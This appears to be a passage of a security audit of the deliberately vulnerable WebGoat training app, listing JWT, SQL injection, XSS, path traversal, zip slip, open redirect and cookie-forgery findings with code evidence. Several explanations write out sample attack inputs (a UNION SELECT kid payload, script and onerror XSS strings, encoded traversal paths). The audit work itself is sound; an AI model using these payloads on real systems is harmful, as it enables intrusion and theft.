  124      } catch (ExpiredJwtException e) {
  125        user = (String) e.getClaims().get("user");
  126        refreshToken = (String) json.get("refresh_token");
  127      }
...
  131      } else if (validRefreshTokens.contains(refreshToken)) {
  132        validRefreshTokens.remove(refreshToken);
  133        return ok(createNewTokens(user));
```
- **Explanation**: The `/JWT/refresh/newToken` endpoint deliberately swallows `ExpiredJwtException` and still extracts the `user` claim from the expired token, then mints a brand-new valid access token for that user. Combined with the fact that the refresh token is only checked for membership in a global list — never bound to the user in the JWT — an attacker who holds any valid refresh token (e.g., obtained by logging in as their own low-privilege account "Jerry") can pair it with an expired token for a victim user ("Tom") and receive freshly signed access tokens for the victim. Impact: authentication-impersonation/privilege escalation of an expired session. Additionally, refresh tokens are single-use but never rotated per user and are stored in an unbounded static list with no expiry, so a stolen refresh token remains replayable in the window before use. Refresh tokens must be cryptographically tied to the presenting token/user, and expired tokens must be rejected as the basis for re-issuance.

### [MEDIUM] Access token issued with future `iat` (issued-at 10 days ahead)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:71`
- **CWE**: CWE-759 (reliance on a single factor without expiration bound — token validity misconfiguration)
- **Evidence**:
```
  71              .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
```
- **Explanation**: The issued-at timestamp is set 10 days in the future, and no expiration (`exp`) claim is ever set. The resulting access token never expires according to any validator that relies on `exp`, and the bogus future `iat` breaks any logic (client- or server-side) that bounds token lifetime or rejects not-yet-valid tokens. Long-lived, non-expiring access tokens dramatically increase the impact of any token theft or forgery. Tokens should carry a short-lived `exp` claim that the parser is configured to enforce.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] JWT signing key is a weak, hardcoded dictionary value enabling token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HS256 signing key is chosen from a hardcoded list of only 5 dictionary words. An attacker can obtain a legitimately signed token from `/JWT/secret/gettoken`, then brute-force the HMAC key offline against the 5 candidates (or run a standard JWT dictionary attack). Once the key is recovered, the attacker can forge a token with `"username": "WebGoat"` and any `Role` claim (e.g., admin) and pass the `login()` check at line 70, achieving complete authentication/authorization bypass. Even absent brute-forcing, the key space of 5 values makes the signature verification meaningless.

### [MEDIUM] Use of non-cryptographic `java.util.Random` to select the secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-338 (Use of Cryptographically Weak Pseudo-Random Number Generator)
- **Evidence**:
```java
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is seeded predictably (from system time/nanotime), not `SecureRandom`. Since selection happens at class-load time and the output space is only 5 values anyway, an attacker who knows the application start time (e.g., from an exposed health endpoint or log timestamps) can reproduce the seed and predict which secret was selected without even brute-forcing tokens, then forge arbitrary signed JWTs.

### [LOW] Verbose exception messages returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:76-77`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (Exception e) {
  return failed(this).feedback("jwt-invalid-token").output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message from the JWT parser is echoed back in the HTTP response. Parser/library exception text can disclose internal class names, library versions, and parsing behavior details that help an attacker fine-tune token-malformation and signature-bypass attempts against the endpoint.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded, guessable JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
...
.signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
```
- **Explanation**: The HS512 signing key is a hard-coded constant derived from the trivially guessable string `"victory"` (Base64-encoded). It is shipped in the public source and also exposed as a `public static final` field. Any attacker who knows the key can forge arbitrary tokens offline: they can mint a token with `{"admin":"true","user":"Tom"}` and pass every verification in this controller (`getVotes`, `vote`, `resetVotes`), since `Jwts.parser().setSigningKey(JWT_PASSWORD)` will validate their forged token as legitimate. This is a complete authentication/authorization bypass for this API.

### [HIGH] Broken access control: authorization decision based solely on client-supplied `admin` claim
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:200-207`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
Claims claims = (Claims) jwt.getBody();
boolean isAdmin = Boolean.valueOf(String.valueOf(claims.get("admin")));
if (!isAdmin) {
  return failed(this).feedback("jwt-only-admin").build();
} else {
  votes.values().forEach(vote -> vote.reset());
  return success(this).build();
}
```
- **Explanation**: The `resetVotes` endpoint grants admin privileges purely based on the `admin` claim contained in the JWT, which the server itself sets to `"false"` for every user at login. Because the signing key is hard-coded (see previous finding), an attacker can forge a token with `admin: true` — or, in the intended attack flow, tamper with their own token — and invoke this privileged state-changing operation (resetting all votes). There is no server-side role lookup; authorization is delegated to a client-controlled token claim with no additional verification.

### [MEDIUM] Authentication check uses substring matching instead of equality
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111` (also lines 144, 180)
- **CWE**: CWE-285 (Improper Authorization) / CWE-116 (Misleading input validation)
- **Evidence**:
```
private static String validUsers = "TomJerrySylvester";
...
if (validUsers.contains(user)) {
```
- **Explanation**: `String.contains` performs substring matching, so any request with a user parameter that is a substring of `"TomJerrySylvester"` is accepted — e.g. `?user=omJerr`, `?user=Sylv`, or even `?user=TomJerrySylvester`. Authentication is therefore bypassable without knowing a valid username: an attacker can log in as any fabricated name contained in the concatenated string and receive a validly signed `access_token` cookie, gaining the `UserView` data access in `getVotes` and the ability to cast votes in `vote()`. A set-based equality check (`Set.of("Tom","Jerry","Sylvester").contains(user)`) was intended.

### [MEDIUM] JWT tokens never expire (no `exp` claim) and are issued with a future `iat`
- **File**: `src/main/java/org/owasp/lessons/jwt/JWTVotesEndpoint.java:112-119`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
claims.put("admin", "false");
claims.put("user", user);
String token =
    Jwts.builder()
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: The token is created without any `exp` (expiration) claim, so it remains valid forever once issued — a stolen or leaked token cannot be aged out, and there is no server-side session to revoke. Additionally, the `iat` is set 10 days in the future, so the token's issued-at timestamp is bogus, defeating any downstream freshness checks. Combined with the hardcoded signing key, any token forged at any time is accepted indefinitely.

### [LOW] Session cookie missing `HttpOnly` and `Secure` flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120-121`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie, which functions as the authentication credential for the voting API, is set without `HttpOnly` or `Secure` (and without `SameSite`). Any XSS on the application domain can read the token via `document.cookie` and reuse it to call the vote/admin endpoints; without `Secure`, the token can also be leaked over plaintext HTTP connections.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header key lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
    ResultSet rs =
        connection
            .createStatement()
            .executeQuery(
                "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` header of a JWT supplied by the attacker in the `token` request parameter is concatenated directly into a SQL query executed against the `jwt_keys` table. An attacker can craft a token with a malicious `kid` header such as `x' UNION SELECT 'SomeBase64Key' -- ` to make the parser resolve an attacker-chosen signing key. Verifying the token against that key allows the attacker to sign a forged JWT with `username = "Tom"`, pass the verification at lines 90–96, and trigger the privileged `resetVotes` action. Additionally, since the raw `SQLException` message is returned to the user (line 88: `failed(this).output(errorMessage[0])`), error-based SQL injection and database information disclosure (table names, syntax errors revealing schema) are possible. Note this flaw also enables blind/extraction attacks via boolean- or time-based injection since the key resolution success/failure is observable in the response.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Password logged in reversible Base64 encoding (credential exposure in log files)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
  public LogBleedingTask() {
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
  }
```
- **Explanation**: The randomly generated admin password is written to the application log at startup. Base64 is an encoding, not encryption — it is trivially reversible (`Base64.getDecoder().decode(...)`), so the full plaintext password can be recovered by anyone who can read the log files (ops staff, log aggregation systems, attackers who achieve log read access via another flaw, CI/CD log viewers, etc.). Once recovered, the password grants access to the `POST /LogSpoofing/log-bleeding` endpoint as the "Admin" user, since line 43 validates against this exact value. Secrets must never be placed in logs; if generation must be confirmed, log a reference/identifier only, and store the credential hashed or in a secrets store.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [HIGH] Reflected XSS via unsanitized `username` rendered as HTML in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27-32`
- **CWE**: CWE-79
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
```
- **Explanation**: The attacker-controlled `username` parameter is transformed into HTML (`\n` → `<br/>`) and echoed back in the `AttackResult.output`, which the WebGoat front-end renders as HTML in the victim's browser. The only sanitization is a naive blocklist that rejects `<p>` and `<div>`; all other HTML/JavaScript constructs pass through unchanged. An attacker can submit e.g. `x\n<script>alert(document.cookie)</script>admin` or `x\n<img src=x onerror=alert(1)>admin` — neither contains `<p>`/`<div>`, both satisfy the `<br/>`-before-`admin` condition, and both execute arbitrary JavaScript when the response is rendered. Since the endpoint is an unauthenticated `/LogSpoofing/log-spoofing` POST whose result is displayed in the session of the user viewing the lesson output, an attacker can craft a link/request that injects and executes script in that user's browser (session/cookie theft, action CSRF under the victim's identity). The input should be HTML-escaped (or the output rendered as text, not HTML) instead of partially blocking a couple of tags.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [HIGH] Weak password hashing with static, predictable, short salt and fast hash
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916 (also CWE-759 – use of one-way hash with a predictable static salt)
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: The password is hashed with a single round of SHA-256, a fast generic hash unsuitable for password storage, combined with a salt that is static (shared by all users), short, and predictable (concatenated at fixed positions with the username). Because the construction is deterministic and cheap (billions of guesses/sec on GPUs), an attacker who recovers even one of these `userHash` values can mount a very fast offline dictionary/brute-force attack to recover the plaintext password, including for many users at once since the salt is not per-user. Passwords must be hashed with a memory/CPU-hard, salted KDF such as Argon2, bcrypt, scrypt, or PBKDF2 with a unique random per-user salt.

### [HIGH] Exposure of password-derived hash via public getter for display purposes
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:12-18`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```java
@Getter
public class DisplayUser {
  // intended to provide a display version of WebGoatUser for admins to view user attributes
  ...
  private String userHash;
```
- **Explanation**: The class computes a value derived directly from the user's plaintext password and Lombok's `@Getter` exposes it via `getUserHash()`. Since this object is explicitly intended to be rendered for admins ("display version of WebGoatUser ... to view user attributes"), the password hash is delivered to the client/UI. Any admin (or anyone who can reach that admin view, e.g., via broken access control) can harvest hashes for all users and crack them offline — which, combined with the weak static-salt SHA-256 scheme above, means real plaintext passwords can be recovered. Password-verification material should never leave the server.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [MEDIUM] Hardcoded static password salt (no per-user salt)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-759 (Use of a One-Way Hash without a Salt) / CWE-760 (Use of a One-Way Hash with a Predictable Salt)
- **Evidence**:
```java
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The password salts are hardcoded, static string constants. Every account within the "simple" and "admin" groups shares the same fixed salt, which defeats the purpose of salting: identical passwords produce identical hashes, and the salt value is trivially known (it ships in the source/jar), enabling efficient rainbow-table or precomputed dictionary attacks against the stored password hashes of this lesson's user accounts. Best practice is a unique, cryptographically random per-user salt stored alongside the hash (or better, a memory-hard KDF such as bcrypt/Argon2 that embeds its own salt). Note: since this is an intentionally vulnerable WebGoat training lesson, these constants may be deliberate lesson fixtures rather than an accidental flaw — but as written, the constants represent a real cryptographic weakness pattern.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing authorization on user creation endpoint (broken access control)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-81`
- **CWE**: CWE-862
- **Evidence**:
```
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
```
- **Explanation**: The `addUser` endpoint accepts a fully attacker-controlled `User` object via `@RequestBody` and persists it without any authentication/authorization check — unlike `usersFixed` (line 65-74), which at least verifies admin privileges. Any authenticated (or unauthenticated, if the route is not otherwise secured) user can POST to both `/access-control/users` and `/access-control/users-admin-fix` and create arbitrary accounts. Because the entire `User` entity is bound from the request (mass assignment), the attacker can set privileged fields such as the admin/role flag, creating an admin account and achieving full privilege escalation.

### [MEDIUM] User listing endpoints expose all accounts without access control
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33-59`
- **CWE**: CWE-862
- **Evidence**:
```
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  List<User> allUsers = userRepository.findAllUsers();
  ...
  displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
and
```
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
```
- **Explanation**: Both `GET /access-control/users` handlers return the full list of users (via `DisplayUser`, constructed with `PASSWORD_SALT_SIMPLE`) to any caller, with no role check or ownership scoping — in contrast to `usersFixed`, which correctly restricts access to admins. Any user can enumerate all accounts and obtain the per-user data exposed by `DisplayUser` (which includes salt-derived password material), enabling follow-up attacks such as offline password cracking or account targeting.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect via Unvalidated User-Supplied URL
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view name with no validation against an allowlist of trusted hosts or scheme. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com/phish` (or `//evil.example.com`, or `url=https://trusted.com@evil.example.com`) and distribute it to victims. Because the redirect originates from the legitimate application's domain, victims and automated filters are more likely to trust the URL; the victim is then silently forwarded to the attacker-controlled site, enabling phishing, credential harvesting, or laundering the trusted domain's reputation. The redirect response also leaks the victim to the attacker's server (e.g., with tokens in the referrer if present). Exploitability is real and direct: any GET request to the endpoint with an arbitrary `url` value results in a 302 to an attacker-chosen destination.

Note: while the code comment indicates this is an intentionally vulnerable lesson endpoint (WebGoat training application), the vulnerability itself is genuine and exploitable as described.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal via user-controlled `fullName` in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39-43`
- **CWE**: CWE-22
- **Evidence**:
```java
@PostMapping(
    value = "/PathTraversal/profile-upload",
    consumes = ALL_VALUE,
    produces = APPLICATION_JSON_VALUE)
@ResponseBody
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The `fullName` request parameter is attacker-controlled and is passed unvalidated into `execute()` (inherited from `ProfileUploadBase`), where it is used to construct the destination file path for the uploaded image. No sanitization or canonicalization of the value occurs anywhere in this controller before it reaches file-system operations. An attacker can submit a multipart request with `fullName` containing traversal sequences (e.g., `../../../../../etc/passwd`, or on Windows `..\..\secret.png`) to write the uploaded file to arbitrary locations outside the intended profile directory — e.g., overwriting configuration files, planting a `.jsp` payload in a servable web root, or overwriting the `ssh authorized_keys` of a user, depending on the runtime privileges of the WebGoat process. The upload also accepts any content type (`consumes = ALL_VALUE`) with no file-type validation, which enables uploading arbitrary executable or script content to the traversal target. Correspondingly, the `GET /PathTraversal/profile-picture` endpoint (line 46-50) serves files from paths derived from these stored names, so a traversal write here directly chains into arbitrary file read back to the attacker.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal in uploaded file name allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is fully attacker-controlled (request parameter) and is concatenated into a `File` path without any sanitization or canonicalization check before writing. A value such as `../../../../../../tmp/evil.jpg` (or on Windows `..\..\..\evil.jsp`) escapes the per-user upload directory, letting the attacker create or overwrite arbitrary files on the server with arbitrary content (the uploaded bytes). This can lead to code execution (e.g., overwriting startup scripts, cron files, or application resources), corrupting system files, or planting malicious files. The `attemptWasMade()` check on line 55 only *detects* the traversal after the fact to award lesson credit — the write has already occurred and is never blocked or reverted.

### [HIGH] Path traversal and arbitrary recursive directory deletion via username parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70-74`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: `username` is attacker-controlled and is concatenated into a filesystem path without validation. By supplying a username such as `../../..`, the resolved path points outside `webGoatHomeDirectory`, and `FileSystemUtils.deleteRecursively` will **recursively delete an arbitrary directory** the process has access to (e.g., wiping application or system directories), followed by recreating it as an empty directory. This causes destructive denial of service and data loss, and the subsequent `Files.createDirectories` also creates attacker-chosen directories at traversed locations.

### [LOW] Leakage of internal exception message (filesystem paths) in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:63-65`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (IOException e) {
  return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: The raw `IOException` message is returned to the client. Java IO exception messages typically contain full canonical filesystem paths (e.g., `java.io.FileNotFoundException: /home/webgoat/... (Permission denied)`), which helps an attacker map the server directory structure and refine path-traversal payloads, and may disclose the OS user and installation layout.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization via naive "../" stripping (bypassable filter)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against path traversal is a single non-recursive `String.replace("../", "")` applied to the user-controlled `fullName` parameter, which is later used by `ProfileUploadBase.execute(...)` to build the destination file path for the uploaded file. This sanitization is trivially bypassable: because the replacement runs only once over the raw string, an attacker can supply `....//....//etc/passwd` — after removal of the inner `../` sequences, the remaining characters re-form `../../`, escaping the upload directory. Encoded forms (e.g. `..%2F..%2F`) or absolute paths may also bypass the check depending on how the base class resolves the path. An attacker can therefore write arbitrary files to locations outside the intended upload directory with server privileges (e.g. overwriting configuration files, cron scripts, or injecting into web-served resources), leading to remote code execution or full filesystem compromise. A robust fix requires canonicalizing the path (`Path.normalize()` / `getCanonicalPath()`) and verifying the resolved target remains within the intended base directory, rather than filtering input strings.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal in picture retrieval bypassed via URL-encoded input (arbitrary file read)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
try {
  var id = request.getParameter("id");
  var catPicture =
      new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist check is applied to the *raw* query string, but `request.getParameter("id")` returns the *URL-decoded* value. An attacker simply percent-encodes the traversal payload (e.g. `?id=%2e%2e%2fpath-traversal-secret` or `?id=..%2f..%2fetc%2fpasswd`) so the raw query string contains neither `..` nor `/`, while the decoded `id` used in `new File(catPicturesDirectory, id + ".jpg")` does. Since `File(parent, child)` resolves `..` segments, this reads arbitrary files (constrained to the appended `.jpg` suffix, but that includes the secret file at `../path-traversal-secret.jpg` relative to the cats directory, and any other `.jpg` on the filesystem) and returns their contents in the HTTP response body (line 104-107). Impact: disclosure of sensitive files and bypass of the intended access control on the picture endpoint.

### [MEDIUM] Arbitrary directory listing disclosure via same traversal bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-200
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the resolved file does not exist, the endpoint returns a comma-separated listing of all files in the resolved file's parent directory. Combined with the URL-encoding bypass of the `..`/`/` blacklist (the `id` parameter is decoded before being passed to `File`), an attacker can point the resolved path at any directory (e.g. `?id=..%2f..%2fnonexistent` lists the contents of the WebGoat home directory, and further `../` segments list arbitrary system directories). Impact: filesystem structure and file-name disclosure on the server, which aids further exploitation.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip: unchecked zip entry paths allow arbitrary file write (path traversal)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22
- **Evidence**:
```java
      ZipEntry e = entries.nextElement();
      File f = new File(tmpZipDirectory.toFile(), e.getName());
      InputStream is = zip.getInputStream(e);
      Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The zip entry name (`e.getName()`) is concatenated with the destination directory without validating that the resolved path stays inside `tmpZipDirectory` (no canonical-path/`startsWith` check). An attacker crafts a zip whose entries contain names like `../../../../etc/cron.d/evil` or `..\..\..\WebGoat\../../startup.bat`. `new File(parent, "../..")` resolves outside the temp directory, and `Files.copy(..., REPLACE_EXISTING)` then writes attacker-controlled content to an arbitrary location writable by the server process. Impact includes overwriting configuration files, planted code in classpath directories (leading to remote code execution on restart), overwriting user profile pictures of other users, or overwriting startup scripts. The endpoint is authenticated per-user but the extraction itself performs no entry-name sanitization at all.

### [MEDIUM] Path traversal via attacker-controlled upload filename when saving the zip
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```java
      var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
      FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is fully attacker-controlled (it comes from the multipart `filename` header) and is used unvalidated as the target filename. A multipart filename such as `../../../../tmp/evil.zip` (or `....//....//` sequences, which bypass naive extension checks since the name still ends in `.zip`) causes `Path.resolve` to escape the temp directory, letting the attacker write the uploaded file contents to an arbitrary path on the server. Impact: arbitrary file write (limited to attacker-supplied file bytes), which can be chained to overwrite configuration or drop files in writable code directories.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication cookie lacks integrity protection and can be forged
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-98`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      ...
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
```
- **Explanation**: The session/authorization decision for `spoof_auth` is made purely from the *decoded* cookie value. `EncDec` is an encoder/decoder pair (package `...spoofcookie.encoders.EncDec`) — it applies a reversible, unkeyed transformation, not a keyed MAC or signature. Any attacker who can produce a value that `EncDec.decode` turns into `tom` (e.g. by running the same public encoder in the application, or by capturing and re-encoding another user's cookie value) is fully authenticated as user `tom`, bypassing the login flow entirely. There is no secret, no signature, no server-side session state to verify, so the cookie is trivially forgeable — an authentication bypass. (Note: this is intentional in the WebGoat lesson design, but it is nonetheless a genuine broken-authentication pattern if this code is reused outside the lesson context.)

### [MEDIUM] Hardcoded plaintext credentials in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Username/password pairs, including an `admin` account with password `admin`, are stored as plaintext constants compiled into the artifact. Anyone with access to the source code, the compiled jar, or decompiled classes obtains valid administrative credentials, and the passwords cannot be rotated or managed per-user. Proper handling requires storing salted password hashes in a backed credential store, never literal secrets in code.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Cookie "protection" implemented as trivially reversible encoding (no cryptography), enabling full cookie forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
  public static String encode(final String value) {
    ...
    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }

  public static String decode(final String encodedValue) throws IllegalArgumentException {
    ...
    String decoded = base64Decode(encodedValue);
    decoded = hexDecode(decoded);
    decoded = revert(decoded);
    return decoded.substring(0, decoded.length() - SALT.length());
  }
```
- **Explanation**: The value entrusted to this class (an authentication/session cookie in the spoof-cookie lesson) is protected only by Base64 → hex → string reversal, all of which are fully reversible by anyone. The `SALT` provides no security: it is simply appended before the reversible transformations and stripped by the public `decode()` method, so an attacker who possesses any valid cookie token can recover the plaintext and the salt with a single call to `decode()`, then craft an arbitrary value (e.g., another user's identity or a role flag), run it through the same public transformations, and forge a cookie the server will accept as legitimate. There is no keyed MAC (HMAC), no encryption with a server-only secret, and no signature, so the token has zero integrity or authenticity guarantees — complete cookie-forgery/privilege-escalation impact for any feature relying on this encoding. This is the classic "home-grown obfuscation used as security" anti-pattern (CWE-327). The fix is to authenticate the cookie with an HMAC-SHA256 over the value using a server-side secret key, or use a proper signed session mechanism (e.g., Spring Security session handling).

